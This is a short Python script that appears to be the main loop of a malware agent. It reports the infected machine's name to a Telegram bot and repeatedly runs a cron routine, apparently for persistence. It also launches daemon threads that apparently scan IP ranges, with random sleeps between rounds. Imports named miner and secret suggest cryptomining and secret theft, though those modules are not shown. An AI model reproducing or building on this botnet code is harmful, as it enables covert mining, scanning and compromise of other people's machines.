import  time , threading , random

from miner  import miner
from atila  import  get_range
from proc import proc
from secret import secret
from cron import cron
from bot import bot_tgram
from exec  import uname_n


def main() :
   

 machine_name = uname_n()
 
 msg_to_bot = f'agent {machine_name} get_ip  now ...' 

 bot_tgram(msg_to_bot)




 while True:
  

  cron()


  ss = threading.Thread(target=get_range, daemon=True)
  ss.start()

 
   








  n_sleep = random.randint(1, 10)   # 1 a 10, inclusive
  print(n_sleep)
  time.sleep(n_sleep)

  
#sleep random  num






main()

 




